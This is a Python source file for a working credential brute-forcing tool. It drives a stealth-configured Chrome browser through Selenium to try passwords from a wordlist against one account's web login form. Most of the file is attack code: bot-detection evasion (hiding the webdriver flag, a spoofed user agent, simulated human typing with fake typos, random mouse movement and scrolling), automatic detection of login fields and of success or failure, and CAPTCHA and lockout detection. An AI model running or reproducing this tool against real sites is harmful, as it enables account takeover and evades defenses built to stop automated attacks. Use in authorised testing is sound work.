#!/usr/bin/env python3
"""
Automated Password Testing Tool  v4.2
Selenium-powered  |  Stealth & Anti-Detection Enhanced
Detailed Reporting  |  MFA/CAPTCHA Detection
"""

import time, sys, os, re, random, uuid
from datetime import datetime
from pathlib import Path
from urllib.parse import urljoin, urlparse

import requests
from bs4 import BeautifulSoup

try:
    from selenium import webdriver
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    from selenium.webdriver.chrome.options import Options
    from selenium.webdriver.common.keys import Keys
    from selenium.webdriver.common.action_chains import ActionChains
    from selenium.common.exceptions import (
        NoSuchElementException, TimeoutException,
        ElementNotInteractableException, WebDriverException,
        StaleElementReferenceException,
    )
    SELENIUM_OK = True
except ImportError:
    SELENIUM_OK = False


# ── Helpers ───────────────────────────────────────────────────────────────────

BANNER = """
╔══════════════════════════════════════════════════════════════════════╗
║   Automated Password Testing Tool  v4.2                             ║
║   Stealth & Anti-Detection  •  Full Detailed Reporting               ║
╚══════════════════════════════════════════════════════════════════════╝
"""

def log(msg, level="INFO"):
    icons = {"INFO": "[*]", "SUCCESS": "[+]", "ERROR": "[!]", "DEBUG": "[~]", "WARN": "[!]"}
    print(f"{icons.get(level,'[*]')} {msg}")

def normalize_url(url):
    url = url.strip()
    if not urlparse(url).scheme:
        url = "https://" + url
    return url

def jitter_sleep(base, spread=0.8):
    time.sleep(max(0.3, base + random.uniform(-spread, spread)))

def type_human(element, text):
    """Type text like a human: varying speeds, occasional mistakes and pauses."""
    element.clear()
    for i, ch in enumerate(text):
        # Occasional "thinking" pause
        if i > 0 and random.random() < 0.1:
            time.sleep(random.uniform(0.3, 0.8))
        
        # Occasional mistake and backspace
        if random.random() < 0.03:
            wrong_char = random.choice('abcdefghijklmnopqrstuvwxyz')
            element.send_keys(wrong_char)
            time.sleep(random.uniform(0.1, 0.3))
            element.send_keys(Keys.BACKSPACE)
            time.sleep(random.uniform(0.1, 0.3))

        element.send_keys(ch)
        time.sleep(random.uniform(0.06, 0.22))


# ── Patterns ──────────────────────────────────────────────────────────────────

USER_PATTERNS  = ['user','username','email','login','account', 'userid','user_name','uname','mail','loginid']
PASS_PATTERNS  = ['pass','password','pwd','passwd','passw']

SUCCESS_KW = [
    'logged in successfully', 'login successful', 'welcome', 'dashboard',
    'log out', 'logout', 'sign out', 'signout', 'my account', 'your profile',
    '"success":true', '"authenticated":true', '"token":', 'access_token',
]

FAILURE_KW = [
    'invalid username', 'invalid password', 'incorrect password',
    'wrong password', 'bad credentials', 'authentication failed',
    'login failed', 'sign in failed', 'account not found',
    '"success":false', '"authenticated":false',
]

DETECTION_PATTERNS = [
    'g-recaptcha', 'h-captcha', 'cf-turnstile', # IDs
    'verify you are a human', 'complete the security check',
    'verification code sent', 'six-digit security code',
    'please solve the puzzle', 'press and hold'
]

# A dictionary attack tries MANY passwords against ONE account -- exactly
# the scenario an account-lockout defense exists to stop. Recognizing it
# engaged is a materially different, more useful result than one more
# generic FAILED, and a reason to stop rather than keep grinding a
# ~9999-word wordlist against an account that's already locked (each
# Selenium attempt costs ~10-15s, so continuing here is expensive, not
# just noisy).
LOCKOUT_KW = [
    'account locked', 'account is locked', 'account has been locked',
    'temporarily locked', 'temporarily blocked', 'account suspended',
    'too many attempts', 'too many failed attempts', 'try again later',
    'locked out', 'account disabled', 'exceeded the maximum',
]


# ── Selenium tester ───────────────────────────────────────────────────────────

class PasswordTester:

    def __init__(self, target_url, username, password_file,
                 delay=2.0, max_attempts=None, headless=True, verbose=False, session_cookie="", proxy=""):
        self.target_url    = normalize_url(target_url)
        self.username      = username
        self.password_file = password_file
        self.delay         = delay
        self.max_attempts  = max_attempts
        self.headless      = headless
        self.verbose       = verbose
        self.session_cookie = session_cookie
        self.proxy         = proxy
        self.passwords     = []
        self.attempts_log  = []  # Store (password, status)
        self.driver        = None
        self.start_time    = datetime.now()
        # Set by _check_for_interventions()/_check_for_lockout() when the
        # target's own defenses engage -- run() checks this after each
        # attempt to stop early instead of grinding the rest of the
        # wordlist against a wall that's already up.
        self.halt_reason   = None
        # Known-wrong-password baseline (now_url, page_source) captured once
        # at the start of run() -- see _capture_baseline(). None until set,
        # or if capture failed (fails OPEN: heuristic #1 in _is_success,
        # the URL-change signal, is independently strong and isn't gated
        # by this; only the keyword heuristic is).
        self._baseline = None

    def _start_driver(self):
        opts = Options()
        if self.headless:
            opts.add_argument('--headless=new')
        if self.proxy:
            opts.add_argument(f'--proxy-server={self.proxy}')
        
        # Anti-Detection Options
        opts.add_argument('--no-sandbox')
        opts.add_argument('--disable-dev-shm-usage')
        opts.add_argument('--disable-blink-features=AutomationControlled')
        opts.add_experimental_option('excludeSwitches', ['enable-automation'])
        opts.add_experimental_option('useAutomationExtension', False)
        
        # Realistic User Agent
        ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36"
        opts.add_argument(f'user-agent={ua}')
        
        # Extra Stealth
        opts.add_argument('--disable-infobars')
        opts.add_argument('--disable-notifications')
        
        self.driver = webdriver.Chrome(options=opts)
        
        # Patch navigator.webdriver
        self.driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
        
        # Set window size to something common but randomized
        w = random.randint(1280, 1920)
        h = random.randint(720, 1080)
        self.driver.set_window_size(w, h)

        # Inject session cookie if provided
        if self.session_cookie:
            try:
                self.driver.get(self.target_url)
                for chunk in self.session_cookie.split(";"):
                    chunk = chunk.strip()
                    if "=" in chunk:
                        k, v = chunk.split("=", 1)
                        self.driver.add_cookie({
                            "name": k.strip(),
                            "value": v.strip(),
                            "path": "/"
                        })
                self.driver.get(self.target_url)
            except Exception as e:
                log(f"Failed to inject session cookie in Selenium: {e}", "WARN")

    def _quit_driver(self):
        if self.driver:
            try: self.driver.quit()
            except Exception: pass
            self.driver = None

    def load_passwords(self):
        p = Path(self.password_file)
        if not p.exists():
            log(f"Password file '{self.password_file}' not found", "ERROR")
            return False
        with open(p, encoding='utf-8', errors='ignore') as f:
            self.passwords = [
                ln.strip() for ln in f
                if ln.strip() and not ln.strip().startswith('#')
            ]
        if self.max_attempts:
            self.passwords = self.passwords[:self.max_attempts]
        if not self.passwords:
            log("No passwords found in file", "ERROR")
            return False
        log(f"Loaded {len(self.passwords)} password(s)", "SUCCESS")
        return True

    def _find_el(self, *selectors):
        for by, val in selectors:
            try:
                el = self.driver.find_element(by, val)
                if el.is_displayed():
                    return el
            except (NoSuchElementException, StaleElementReferenceException):
                continue
        return None

    def _find_fields(self):
        pass_el = self._find_el((By.CSS_SELECTOR, 'input[type="password"]'))
        if not pass_el:
            return None, None

        user_sel = []
        for p in USER_PATTERNS:
            user_sel += [
                (By.CSS_SELECTOR, f'input[name="{p}"]'),
                (By.CSS_SELECTOR, f'input[id="{p}"]'),
                (By.CSS_SELECTOR, f'input[name*="{p}"]'),
                (By.CSS_SELECTOR, f'input[id*="{p}"]'),
                (By.CSS_SELECTOR, f'input[placeholder*="{p}"]'),
            ]
        user_el = self._find_el(*user_sel)

        if not user_el:
            for inp in self.driver.find_elements(By.TAG_NAME, 'input'):
                t = (inp.get_attribute('type') or 'text').lower()
                if t in ('text', 'email') and inp.is_displayed():
                    user_el = inp
                    break

        return user_el, pass_el

    def _has_visible_error(self):
        ERROR_SELECTORS = [
            '[id*="error"]', '[class*="error-message"]',
            '[class*="alert-danger"]', '[class*="alert-error"]',
            '[class*="login-error"]', '[class*="form-error"]',
            '.wpcf7-not-valid-tip', '.notice-error',
        ]
        for sel in ERROR_SELECTORS:
            try:
                els = self.driver.find_elements(By.CSS_SELECTOR, sel)
                for el in els:
                    txt = el.text.strip()
                    if el.is_displayed() and txt:
                        if self.verbose:
                            log(f"Visible error element matched ({sel}): \"{txt[:80]}\"", "DEBUG")
                        return True
            except Exception:
                continue

        # Fallback: a whole-page substring scan for generic failure phrases.
        # Deliberately a last resort, not the first check -- on a real,
        # content-rich app (not a bare test fixture) these generic English
        # words ("denied", "unauthorized", "failed", ...) can legitimately
        # appear in unrelated copy on a page you actually got INTO (nav
        # labels, security disclaimers, help text). A false hit here reads
        # as "still logged out" even after a real successful login, so log
        # exactly which phrase matched -- that's the fastest way to tell a
        # real block apart from an incidental word match on the real page.
        src = self.driver.page_source.lower()
        for kw in FAILURE_KW:
            if kw in src:
                if self.verbose:
                    log(f"Whole-page failure-keyword fallback matched: \"{kw}\" "
                        f"(current url: {self.driver.current_url})", "DEBUG")
                return True

        return False

    def _check_for_lockout(self):
        """Whole-page scan for an explicit account-lockout message. Sets
        self.halt_reason so run() stops the wordlist instead of continuing
        to grind an account that's already locked."""
        src = self.driver.page_source.lower()
        for kw in LOCKOUT_KW:
            if kw in src:
                log(f"Account lockout message detected: \"{kw}\" -- stopping rather than "
                    f"continuing against a locked account.", "WARN")
                self.halt_reason = "LOCKED_OUT"
                return True
        return False

    def _check_for_interventions(self):
        """Detect actual CAPTCHA or MFA screens with higher precision to avoid false positives."""
        src = self.driver.page_source.lower()
        
        # 1. Check for specific visible CAPTCHA elements
        captcha_indicators = [
            "iframe[src*='captcha']", "iframe[src*='recaptcha']", 
            "div[class*='captcha']", "#cf-turnstile", ".g-recaptcha"
        ]
        
        challenge_visible = False
        for selector in captcha_indicators:
            try:
                els = self.driver.find_elements(By.CSS_SELECTOR, selector)
                if any(el.is_displayed() for el in els):
                    challenge_visible = True
                    break
            except Exception: continue

        # 2. Check for specific unique phrases (only if no iframe found)
        if not challenge_visible:
            for pattern in DETECTION_PATTERNS:
                if pattern in src:
                    challenge_visible = True
                    break
                    
        if challenge_visible:
            log("Security Challenge Detected. Manual intervention required.", "WARN")
            if self.headless:
                # In headless mode there is no one to solve the challenge —
                # waiting up to 5 minutes here just stalls every remaining
                # password attempt for no benefit. Fail this attempt fast
                # and let the caller decide (e.g. surface it as a finding:
                # "target enforces a CAPTCHA/challenge under brute-force").
                log("HEADLESS MODE: Challenge cannot be solved manually. Skipping wait and failing this attempt.", "ERROR")
                # This is a site-wide gate, not a per-password outcome --
                # every remaining password would just hit the same wall.
                # Previously this returned False with no further effect:
                # the caller never checked it, so the full wordlist ground
                # on regardless, re-triggering (and re-logging as ordinary
                # FAILED) the same CAPTCHA on every subsequent attempt.
                self.halt_reason = "CAPTCHA_BLOCKED"
                return False

            # Wait for user to solve it
            start_wait = time.time()
            while True:
                time.sleep(3)
                still_there = False
                for selector in captcha_indicators:
                    try:
                        if any(el.is_displayed() for el in self.driver.find_elements(By.CSS_SELECTOR, selector)):
                            still_there = True; break
                    except Exception: pass
                if not still_there:
                    for p in DETECTION_PATTERNS:
                        if p in self.driver.page_source.lower():
                            still_there = True; break
                
                if not still_there:
                    log("Challenge resolved.", "SUCCESS")
                    return True
                
                if time.time() - start_wait > 300: # 5 minute timeout
                    log("Timeout waiting for intervention.", "ERROR")
                    return False
        return False

    def _random_scroll(self):
        """Simulate human-like scrolling behavior."""
        try:
            total_height = self.driver.execute_script("return document.body.scrollHeight")
            view_height = self.driver.execute_script("return window.innerHeight")
            if total_height > view_height:
                target = random.randint(100, min(800, total_height - view_height))
                self.driver.execute_script(f"window.scrollTo({{top: {target}, behavior: 'smooth'}})")
                time.sleep(random.uniform(0.5, 1.5))
        except Exception: pass

    def _stealth_move(self):
        """Simulate realistic, non-linear mouse movements."""
        try:
            action = ActionChains(self.driver)
            body = self.driver.find_element(By.TAG_NAME, "body")
            for _ in range(random.randint(1, 3)):
                x = random.randint(0, 500)
                y = random.randint(0, 500)
                action.move_to_element_with_offset(body, x, y).perform()
                time.sleep(random.uniform(0.1, 0.4))
        except Exception: pass

    def _is_success(self, before_url, is_baseline=False):
        now_url = self.driver.current_url
        now_lower = now_url.lower()

        if is_baseline:
            # Just capture the shape of a known-wrong password's response
            # and stop -- this is a definitely-wrong random password
            # against the REAL username, so its result tells us nothing
            # about whether login succeeded; it's only here to calibrate
            # what "failed" looks like on this specific target.
            self._baseline = {"now_url": now_lower, "page_source": self.driver.page_source.lower()}
            return False

        # BUG FIX: when the target crashes or the connection is reset mid-
        # request (e.g. an unhandled exception in the server), Chrome
        # navigates to its own internal error page -- typically
        # chrome-error://chromewebdata/ or an about:/data: URL. That URL
        # trivially satisfies heuristic #1 below (it "changed" and contains
        # none of "login"/"error"/"404"), so a target that merely crashed on
        # this attempt was being reported as a successful login. A real
        # successful login always lands on an actual http(s) page the
        # server served, never a browser-internal scheme.
        if not now_lower.startswith(("http://", "https://")):
            return False

        login_tokens = ('login', 'signin', 'sign-in', 'log-in', 'auth')
        still_on_login = any(t in now_lower for t in login_tokens)

        # 1. URL changed and no longer on login page
        if now_url != before_url and not still_on_login:
            if 'error' not in now_lower and '404' not in now_lower:
                return True

        # 2. Success keywords appear, no visible error, AND (when a
        # baseline is available) the page genuinely differs from what a
        # known-wrong password's response looks like on this target --
        # a static keyword list alone has no per-target ground truth, and
        # a content-rich failure page can legitimately contain a word like
        # "profile" or "welcome" in its nav/footer copy.
        src = self.driver.page_source.lower()
        diverges_from_baseline = (
            self._baseline is None
            or now_lower != self._baseline["now_url"]
            or src != self._baseline["page_source"]
        )
        if any(kw in src for kw in SUCCESS_KW) and diverges_from_baseline:
            if not self._has_visible_error():
                return True
        
        # 3. Detect MFA screen (which technically means password was correct)
        if any(kw in src for kw in ['mfa', '2fa', 'verification code', 'otp']):
            log("MFA/2FA Detected! Password was likely correct, but account is protected.", "SUCCESS")
            return True

        return False


    def _attempt(self, password, is_baseline=False):
        try:
            self.driver.get(self.target_url)
            jitter_sleep(1.0, 0.5)
            self._random_scroll()
            self._stealth_move()
            
            WebDriverWait(self.driver, 15).until(
                EC.presence_of_element_located((By.TAG_NAME, 'input'))
            )
            
            self._check_for_interventions()
            if self.halt_reason:
                return False

        except Exception:
            return False

        user_el, pass_el = self._find_fields()
        if not user_el or not pass_el:
            return False

        before_url = self.driver.current_url
        try:
            # Human-like field interaction
            user_el.click()
            jitter_sleep(0.4, 0.2)
            type_human(user_el, self.username)
            jitter_sleep(0.6, 0.3)
            
            # "Thinking" pause before password
            if random.random() < 0.3:
                self._stealth_move()
                jitter_sleep(0.8, 0.4)

            pass_el.click()
            jitter_sleep(0.4, 0.2)
            type_human(pass_el, password)
            jitter_sleep(0.7, 0.4)
            
            # Submission Logic
            submit = self._find_el(
                (By.CSS_SELECTOR, 'button[type="submit"]'),
                (By.CSS_SELECTOR, 'input[type="submit"]'),
                (By.ID, 'submit'),
                (By.XPATH, '//button[contains(translate(.,"ABC","abc"),"log")]'),
                (By.XPATH, '//button[contains(translate(.,"ABC","abc"),"sign")]'),
                (By.XPATH, '//button[contains(translate(.,"ABC","abc"),"submit")]'),
            )
            
            if submit:
                # Hover before click
                ActionChains(self.driver).move_to_element(submit).perform()
                jitter_sleep(0.2)
                submit.click()
            else:
                pass_el.send_keys(Keys.ENTER)
        except Exception:
            return False

        # Wait for page transition or error
        try:
            WebDriverWait(self.driver, 10).until(
                lambda d: (d.current_url != before_url or self._has_visible_error() or any(k in d.page_source.lower() for k in DETECTION_PATTERNS))
            )
        except Exception:
            pass
        
        # Final check for post-login MFA/CAPTCHA
        self._check_for_interventions()
        if self.halt_reason:
            return False
        self._check_for_lockout()
        if self.halt_reason:
            return False

        return self._is_success(before_url, is_baseline=is_baseline)

    def generate_report(self, final_status):
        """Create a timestamped report file under DBAS_Engine/reports/ (not
        the process's current working directory — writing loose
        report_*.txt files into whatever CWD happened to be active is how
        this repo accumulated dozens of stray files at its root)."""
        now = datetime.now()
        timestamp = now.strftime("%Y-%m-%d_%H-%M-%S")
        reports_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "reports")
        os.makedirs(reports_dir, exist_ok=True)
        filename = os.path.join(reports_dir, f"dictionary_attack_report_{timestamp}.txt")

        # Not redacting the discovered password here -- consistent with the
        # rest of Nyxel's reporting (the JSON/PDF PoC reports also retain the
        # real payload for every module, by design: a PoC needs the actual
        # reproducible value). What genuinely needs hardening is that this
        # file, unlike those, was left world/group-readable on disk with no
        # encryption or access control -- lock it to owner-only.
        with open(filename, "w", encoding="utf-8") as f:
            f.write("="*70 + "\n")
            f.write(f"PASSWORD TESTING REPORT - {now.strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("="*70 + "\n\n")
            f.write(f"Target URL: {self.target_url}\n")
            f.write(f"Username  : {self.username}\n")
            f.write(f"Wordlist  : {self.password_file}\n")
            f.write(f"Duration  : {datetime.now() - self.start_time}\n")
            f.write(f"Result    : {final_status}\n\n")
            
            f.write(f"Total Attempts: {len(self.attempts_log)}\n")
            f.write("-" * 30 + "\n")
            f.write("ATTEMPT LOG:\n")
            for i, (pw, status) in enumerate(self.attempts_log, 1):
                f.write(f"[{i:3d}] {pw:<30} -> {status}\n")
            
            f.write("\n" + "="*70 + "\n")
            f.write("END OF REPORT\n")

        try:
            os.chmod(filename, 0o600)
        except OSError:
            pass

        return filename

    def _capture_baseline(self):
        """
        Fires one attempt with a definitely-wrong, never-real random
        password against the REAL username, through the exact same browser
        flow every real attempt uses, to calibrate what a known-wrong
        password's response looks like on this specific target (see
        _is_success's heuristic #2). Deliberately resets self.halt_reason
        afterward -- a CAPTCHA/lockout signal from this throwaway probe
        must never cause the real campaign to halt before it starts.
        """
        random_password = uuid.uuid4().hex
        try:
            self._attempt(random_password, is_baseline=True)
        except Exception as e:
            log(f"Could not establish a known-wrong-password baseline: {str(e)[:80]} "
                f"-- keyword-based success detection proceeds without it.", "WARN")
        self.halt_reason = None

    def run(self):
        log("Initialising Chrome browser (Stealth Mode Enabled)…")
        self._start_driver()
        self._capture_baseline()
        total = len(self.passwords)
        result = False
        final_status = "FAILED (Password not found)"
        
        try:
            for i, pw in enumerate(self.passwords, 1):
                disp = (pw[:25]+'...') if len(pw)>25 else pw
                print(f"  [{i:3d}/{total:3d}] {disp:<30}", end='', flush=True)

                if self._attempt(pw):
                    print(" ✓ SUCCESS!")
                    self.attempts_log.append((pw, "SUCCESS"))
                    self._banner_found(self.target_url, pw)
                    result = True
                    final_status = f"SUCCESS (Password: {pw})"
                    break
                elif self.halt_reason:
                    # The target's own defenses engaged -- a materially
                    # different, more useful result than a plain wrong
                    # password, and reason to stop rather than grind the
                    # rest of the wordlist against a wall that's already up.
                    print(f" ! {self.halt_reason}")
                    self.attempts_log.append((pw, self.halt_reason))
                    if self.halt_reason == "LOCKED_OUT":
                        final_status = f"STOPPED (account locked out after {i} attempt(s))"
                    else:
                        final_status = f"STOPPED ({self.halt_reason} after {i} attempt(s))"
                    break
                else:
                    print(" ✗ Failed")
                    self.attempts_log.append((pw, "FAILED"))

                jitter_sleep(self.delay)
        
        except KeyboardInterrupt:
            log("Interrupted by user. Generating partial report...", "WARN")
            final_status = "INTERRUPTED"
        finally:
            self._quit_driver()
            report_file = self.generate_report(final_status)
            log(f"Detailed report saved to: {report_file}", "SUCCESS")
            
        return result

    @staticmethod
    def _banner_found(target, password):
        print("\n" + "="*68)
        print("  ✅  VALID CREDENTIALS FOUND!")
        print("="*68)
        print(f"  Target  : {target}")
        print(f"  Password: {password}")
        print("="*68 + "\n")


# ── Interactive prompt ────────────────────────────────────────────────────────

def ask(prompt, default=None):
    val = input(f"  {prompt} [{default}]: ").strip() if default else input(f"  {prompt}: ").strip()
    return val if val or not default else default

def main():
    print(BANNER)
    try:
        url = ask("Target URL")
        user = ask("Username")
        pw_file = ask("Password file", "passwords.txt")
        delay = float(ask("Delay (s)", "2"))
        # Recommendation: Keep window visible if you expect CAPTCHA/MFA
        headless = ask("Show browser window? (yes/no)", "yes").lower() != 'yes'
        
        tester = PasswordTester(url, user, pw_file, delay, headless=headless)
        if tester.load_passwords():
            tester.run()
    except KeyboardInterrupt:
        print("\n[!] Exit.")

if __name__ == "__main__":
    main()